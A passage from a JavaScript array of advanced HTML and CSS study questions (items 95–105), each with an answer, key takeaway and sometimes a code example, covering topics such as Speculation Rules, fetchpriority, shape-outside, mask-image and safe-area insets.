    keyTakeaway: "`blocking=\"render\"` guarantees a critical above-the-fold script (like a View Transition setup or theme loader) completes before first paint."
  },
  {
    id: "html-css-hard-095",
    number: 95,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How does `fetchpriority=\"low\"` help even when `loading=\"lazy\"` is inappropriate?",
    answer: "On an above-the-fold carousel with 5 slides, slide 1 is the LCP image (`fetchpriority=\"high\"`), while off-screen slides 2–5 might be rendered in the initial DOM inside `overflow: hidden` so `loading=\"lazy\"` triggers eagerly or awkwardly. Marking slides 2–5 with `fetchpriority=\"low\"` tells the browser not to let them compete with slide 1's bandwidth.",
    keyTakeaway: "Use `fetchpriority=\"low\"` on secondary carousel slides or non-critical scripts to free bandwidth for the LCP hero."
  },
  {
    id: "html-css-hard-096",
    number: 96,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How does the Speculation Rules API (`<script type=\"speculationrules\">`) enable near-instant MPA navigations?",
    answer: "Speculation Rules use a JSON `<script type=\"speculationrules\">` block to instruct Chromium browsers which same-origin links to `prefetch` or full-page `prerender` in a background tab (for example, `eagerness: \"moderate\"` triggers on link hover/pointerdown), delivering near-0ms LCP on multi-page app navigations.",
    code: `<script type="speculationrules">
{
  "prerender": [{
    "where": { "href_matches": "/docs/*" },
    "eagerness": "moderate"
  }]
}
</script>`,
    language: "html",
    keyTakeaway: "Speculation Rules replace older `<link rel=\"prerender\">` with declarative hover-triggered background prerendering."
  },
  {
    id: "html-css-hard-097",
    number: 97,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What happens in the HTML5 parser when you nest `<div>` inside `<p>` (`<p><div>Hello</div></p>`)?",
    answer: "Per the HTML5 parsing spec, `<p>` cannot contain block-level flow elements like `<div>`, `<ul>`, or `<table>`. When the parser sees `<div>`, it **implicitly closes `</p>`** right before `<div>`, produces `<p></p><div>Hello</div>`, and turns the trailing `</p>` into an extra empty `<p></p>`—a classic cause of React Hydration Mismatch errors!",
    keyTakeaway: "Never nest `<div>`, `<section>`, `<ul>`, or `<table>` inside `<p>`—HTML5 auto-closes `<p>` and causes SSR/React hydration errors."
  },
  {
    id: "html-css-hard-098",
    number: 98,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How do the `form=\"...\"` and `formaction` attributes decouple form controls from `<form>` nesting?",
    answer: "Nested `<form>` elements are invalid in HTML. Placing `form=\"user-form\"` on an `<input>` or `<button>` anywhere in the document associates it with `<form id=\"user-form\">` outside its subtree (ideal inside table rows or modal footers). `formaction` and `formmethod` on a submit `<button>` override the parent form's endpoint per button.",
    code: `<form id="edit-form" action="/save" method="POST"></form>
<footer>
  <button type="submit" form="edit-form">Save</button>
  <button type="submit" form="edit-form" formaction="/delete">Delete</button>
</footer>`,
    language: "html",
    keyTakeaway: "Use `form=\"id\"` instead of illegal nested `<form>` tags to attach external modal/table buttons to a form."
  },
  {
    id: "html-css-hard-099",
    number: 99,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "Why is `navigator.sendBeacon()` (or `<a ping>`) preferred over `fetch()` inside `unload` / link clicks?",
    answer: "Synchronous `XHR` or standard `fetch()` during page navigation/unload is frequently cancelled by the browser as the document tears down. `<a ping=\"/track\">` (note: disabled by default in Firefox) and `navigator.sendBeacon()` queue tiny background POST requests that the browser guarantees to transmit reliably even after the page closes.",
    keyTakeaway: "Never use blocking `fetch` or sync XHR on navigation/exit analytics; use `navigator.sendBeacon()`."
  },
  {
    id: "html-css-hard-100",
    number: 100,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What does `translate=\"no\"` (HTML) do for browser auto-translation tools?",
    answer: "Adding `translate=\"no\"` on elements like brand names, code snippets (`<pre><code>`), or math symbols instructs browser translation engines (Google Translate, Chrome/Edge built-in translators) to leave that subtree untranslated instead of corrupting variable names or brand copy.",
    code: `<code translate="no">grid-template-columns</code>`,
    language: "html",
    keyTakeaway: "Put `translate=\"no\"` on code blocks and brand names so automatic page translators don't translate syntax."
  },
  {
    id: "html-css-hard-101",
    number: 101,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How does `shape-outside` work with `float` for editorial layouts?",
    answer: "`shape-outside` (`circle(50%)`, `polygon(...)`, or an alpha-masked image URL) defines a geometric boundary around a **floated** element so adjacent inline text wraps tightly along curves or diagonals instead of a rectangular bounding box (`shape-margin` adds breathing room).",
    code: `.author-photo {
  float: left;
  width: 140px;
  height: 140px;
  border-radius: 50%;
  shape-outside: circle(50%);
  margin-inline-end: 1.25rem;
}`,
    language: "css",
    keyTakeaway: "`shape-outside` only takes effect on floated elements with explicit dimensions."
  },
  {
    id: "html-css-hard-102",
    number: 102,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How does CSS `mask-image` differ from `clip-path`?",
    answer: "`clip-path` creates a hard vector clipping boundary (binary visible vs invisible, unless SVG-clipped). `mask-image` uses an image's alpha channel (such as a `linear-gradient(to bottom, black 60%, transparent)` or PNG/SVG mask) to create smooth semi-transparent **fades**, soft edges, and complex icon coloring.",
    code: `.fade-scroll {
  mask-image: linear-gradient(to right, black 85%, transparent 100%);
}`,
    language: "css",
    keyTakeaway: "Choose `clip-path` for sharp vector geometry and `mask-image` for soft alpha-gradient fadeouts."
  },
  {
    id: "html-css-hard-103",
    number: 103,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "Why can `1px` CSS borders look thick on Retina/HiDPI screens, and how do subpixel/hairline techniques address it?",
    answer: "On a `2x` or `3x` Retina display, `1px` in CSS maps to 2 or 3 physical device pixels. While some browsers handle fractional CSS values (`0.5px`) cleanly on Retina, Safari/older engines rounded `0.5px` down to `0px` or up to `1px`. True hairline dividers use a `::after` pseudo-element of `height: 1px` scaled by `transform: scaleY(0.5)` inside `@media (min-resolution: 2dppx)`.",
    code: `@media (min-resolution: 2dppx) {
  .hairline::after {
    content: "";
    display: block;
    height: 1px;
    background: #cbd5e1;
    transform: scaleY(0.5);
  }
}`,
    language: "css",
    keyTakeaway: "`transform: scaleY(0.5)` on a `1px` pseudo-element under `min-resolution: 2dppx` yields consistent subpixel hairlines."
  },
  {
    id: "html-css-hard-104",
    number: 104,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How do `viewport-fit=cover` and `env(safe-area-inset-*)` handle notched/rounded phone screens?",
    answer: "By default, iOS Safari letters/pads full-bleed fixed bars to avoid the notch/Dynamic Island and home indicator bar. Setting `<meta name=\"viewport\" content=\"width=device-width, initial-scale=1, viewport-fit=cover\">` expands the canvas edge-to-edge under the hardware cutouts, while CSS `env(safe-area-inset-bottom, 0px)` adds exact hardware-safe padding to sticky bottom bars.",
    code: `.bottom-tab-bar {
  padding-bottom: calc(0.75rem + env(safe-area-inset-bottom, 0px));
}`,
    language: "css",
    keyTakeaway: "Always pair `viewport-fit=cover` with `env(safe-area-inset-*)` padding so buttons never sit beneath iOS home indicators."
  },
  {
    id: "html-css-hard-105",
    number: 105,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How does `isolation: isolate` compare to `contain: layout` for stacking context creation and side effects?",
    answer: "`isolation: isolate` creates **only** a new stacking context with zero layout, paint, or containing-block side effects—it doesn't trap `position: fixed` or clip overflowing dropdowns. `contain: layout` creates a stacking context *plus* a BFC and a containing block for `fixed`/`absolute` descendants.",
    keyTakeaway: "Reach for `isolation: isolate` when you want a pure stacking context boundary with zero layout side effects."
  }
];
